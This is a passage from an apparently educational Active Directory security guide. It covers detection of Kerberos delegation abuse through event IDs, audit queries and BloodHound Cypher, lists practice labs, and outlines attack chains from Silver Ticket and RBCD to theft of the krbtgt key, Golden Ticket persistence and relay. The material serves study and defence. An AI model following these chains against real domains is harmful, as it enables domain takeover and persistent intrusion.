# Settings > Local Policies > Security Options
# "Network security: Configure encryption types allowed for Kerberos"
# -> AES128, AES256, Future encryption types
```

### 8.5 Continuous auditing of delegation ACEs

| Attribute | Meaning | Audit query |
|---|---|---|
| `TRUSTED_FOR_DELEGATION` | Unconstrained | `Get-ADComputer -LDAPFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'` |
| `TRUSTED_TO_AUTH_FOR_DELEGATION` | Protocol Transition | `(userAccountControl:...:=16777216)` |
| `msDS-AllowedToDelegateTo` | Constrained target list | Review every account with a non-empty value |
| `msDS-AllowedToActOnBehalfOfOtherIdentity` | RBCD | Review all machine objects — check who can write it (ACE chain) |

### 8.6 S4U logging

- A **non-empty `Transited Services`** field in Event 4769 means an S4U2Proxy flow occurred — monitor callers outside normal services.
- A surge in Event 4769's **`Service Name`** toward services not normally accessed suggests an S4U chain.
- Correlate 4624 Logon Type 3 where a machine account **impersonates another machine account** in requests.

- Sources: [Microsoft — Protected Users group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group), [Microsoft — Authentication Policies and Silos](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/authentication-policies-and-authentication-policy-silos), [Microsoft — Configuring Kerberos Encryption Types](https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/kerberos-encryption-type)

---

## 9. Detection — log IDs and BloodHound Cypher

### 9.1 Event ID summary

| Event ID | Source | Meaning |
|---|---|---|
| **4768** | Security (DC) | AS-REQ (TGT issuance). If `Certificate Information` is non-empty, it is PKINIT |
| **4769** | Security (DC) | TGS issuance. `Ticket Encryption Type`, `Service Name`, `Transited Services` are key |
| **4770** | Security (DC) | TGT renewal. Abnormal re-renewal patterns are a Golden Ticket signal |
| **4624** | Security (all hosts) | Successful logon. Identify Kerberos/NTLM with `Logon Type` and `Authentication Package` |
| **4625** | Security | Failed logon — password spraying detection |
| **5140 / 5145** | Security | File share access — track SMB access after a Silver Ticket |
| **4648** | Security | **Logon attempt with explicit credentials** — detect the Rubeus `ptt` then `runas` pattern |
| **4672** | Security | Special privileges logon — "admin equivalent" via Golden Ticket |

### 9.2 Event 4769 — abnormal encryption types

| Encryption type code | Meaning | Detection point |
|---|---|---|
| `0x1` / `0x3` | DES | Almost nonexistent in modern environments — extreme legacy |
| `0x11` | AES128 | Normal |
| `0x12` | AES256 | Normal |
| **`0x17`** | **RC4-HMAC** | In an AES-only environment, RC4 requests are a **strong Kerberoasting/Silver Ticket signal** |
| `0x18` | RC4-HMAC-EXP | Very rare |

### 9.3 4770 — renewal

TGT renewal happens normally too, but when **a TGT with the same PAC is kept abnormally long (beyond the default 7 days)** or **the attacker specifies a long TGT lifetime**, you see repeated renewals.

### 9.4 4624 Logon Type correlation

| Logon Type | Meaning | Attack signal |
|---|---|---|
| 2 | Interactive | Interactive DA via Golden Ticket? Rare |
| 3 | Network | PsExec/WMI/SMB — most common after Pass-the-Ticket |
| 4 | Batch | Scheduled tasks — GPO abuse chains |
| 10 | RDP (RemoteInteractive) | Kerberos ticket impersonation logon |

### 9.5 BloodHound Cypher examples

```cypher
// Nodes with Unconstrained Delegation
MATCH (c:Computer {unconstraineddelegation: true})
RETURN c.name, c.operatingsystem ORDER BY c.name

// Nodes with Constrained Delegation targets
MATCH (c)
WHERE c.allowedtodelegate IS NOT NULL AND size(c.allowedtodelegate) > 0
RETURN c.name, c.allowedtodelegate

// RBCD edge (BloodHound v4+)
MATCH p=(a)-[:AllowedToAct]->(b:Computer)
RETURN p LIMIT 25

// Users with an SPN (Kerberoastable)
MATCH (u:User {hasspn: true})
WHERE u.enabled = true
RETURN u.name, u.serviceprincipalnames
```

### 9.6 krbtgt usage anomalies

```cypher
// Check the krbtgt account's own lastlogon (normally krbtgt does not log on)
MATCH (u:User {name: "KRBTGT@CORP.LOCAL"})
RETURN u.lastlogon, u.lastlogontimestamp, u.pwdlastset
```

`Service Name = krbtgt` in Event 4769 occurs in normal flows too, but **when hundreds accumulate in a short time** it is a signal of Golden/Diamond Ticket reuse. Microsoft Defender for Identity alerts on this pattern as "Suspected Golden Ticket".

- Sources: [Microsoft — Kerberos Protocol Events](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/audit-kerberos-service-ticket-operations), [SpecterOps — BloodHound CE](https://support.bloodhoundenterprise.io/), [Microsoft Defender for Identity — Alerts](https://learn.microsoft.com/en-us/defender-for-identity/alerts-overview)

---

## 10. Lab environments (public labs)

| Environment | Techniques covered | Official docs |
|---|---|---|
| [GOAD — North.sevenkingdoms / Essos scenario](https://github.com/Orange-Cyberdefense/GOAD) | Kerberoast, Unconstrained, Constrained, RBCD, Trust Abuse | GOAD README |
| [GOAD-Light](https://github.com/Orange-Cyberdefense/GOAD) | Kerberoast + Constrained chain | Same as above |
| [HTB — Scrambled (retired)](https://www.hackthebox.com/machines/Scrambled) | NTLM-disabled environment, Silver Ticket (MSSQL) | Official HTB writeups |
| [HTB — Intelligence (retired)](https://www.hackthebox.com/machines/Intelligence) | gMSA password extraction (`msDS-ManagedPassword`), RBCD | Same as above |
| [HTB — Timelapse (retired)](https://www.hackthebox.com/machines/Timelapse) | PowerShell session after obtaining LAPS password | Same as above |
| [HTB — Outdated (retired)](https://www.hackthebox.com/machines/Outdated) | Shadow Credentials + Follina chaining | Same as above |
| [HTB — Multimaster (retired)](https://www.hackthebox.com/machines/Multimaster) | SQL + Kerberoast + AS-REP | Same as above |
| [HTB — Blackfield (retired)](https://www.hackthebox.com/machines/Blackfield) | AS-REP Roast + LAPS + DCSync (Kerberos switch) | Same as above |

When practicing Silver/Golden Tickets, record **the PAC contents (RID, groups) and lifetime of every ticket you issue**, and clean up the temporary `KRB5CCNAME` before you finish. If this were a production environment, **be sure to include in your recovery plan the fact that issued tickets remain valid within their lifetime**.

---

## 11. Attacks leading to the next step

- **All the way to DC takeover**: Silver Ticket (`cifs/dc01`) or RBCD + S4U to access the DC machine account → **obtain the krbtgt NT/AES** with `secretsdump -just-dc` → permanent persistence with a Golden Ticket. Without resetting krbtgt twice, the N-1 key remains and **the attacker's ticket stays valid even after the reset**.
- **Re-entry via AD CS**: even without holding krbtgt, by impersonating a machine account you can obtain the DC machine certificate through the [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]] ESC1/ESC8 paths and **exfiltrate the krbtgt or other core account hashes with UnPAC-the-hash**. This amounts to "getting the Golden Ticket back through the PKI path".
- **Intersection with relay**: PetitPotam → ntlmrelayx `--adcs` → PKINIT → UnPAC-the-hash, seen in [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]], acts as the **"credential supply source" of the Kerberos chain**. Reading both posts together, attackers move in a two-stage structure: **"first collect credentials (hashes/keys) → then expand the blast radius with ticket forgery/delegation"**.
- **Persistence**: Golden Ticket, Shadow Credentials, adding AdminSDHolder ACLs, and repeated Silver Ticket issuance for service accounts each have **different detection points**, so layering multiple persistences is red team practice. On the defense side, keep in mind that a krbtgt reset alone **does not** cut off every path.
- **ACL chains**: the chain of **obtaining the delegation settings themselves via ACEs** continues in [[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|Advanced AD — A Complete Guide to ACL Privilege Chains and DCSync]]. BloodHound's `AddAllowedToAct`, `WriteSPN`, and `AddKeyCredentialLink` edges are exactly the attack preconditions of this post.

---

- Source collection: [harmj0y — The Delegation Explosion](https://posts.specterops.io/s4u2pwnage-5547921c0196), [Elad Shamir — Wagging the Dog](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html), [GhostPack/Rubeus README](https://github.com/GhostPack/Rubeus), [fortra/impacket README](https://github.com/fortra/impacket), [SpecterOps — Kerberos & Ticket attack blog](https://posts.specterops.io/), [Microsoft — Protected Users](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group), [Microsoft — KRBTGT reset](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/ad-forest-recovery-reset-krbtgt), [Microsoft — Kerberos Encryption Types](https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/kerberos-encryption-type), [Charlie Clark — Diamond & Sapphire](https://www.semperis.com/blog/a-diamond-and-a-sapphire/), [Sean Metcalf — Golden Ticket](https://adsecurity.org/?p=1640), [Orange Cyberdefense GOAD](https://github.com/Orange-Cyberdefense/GOAD)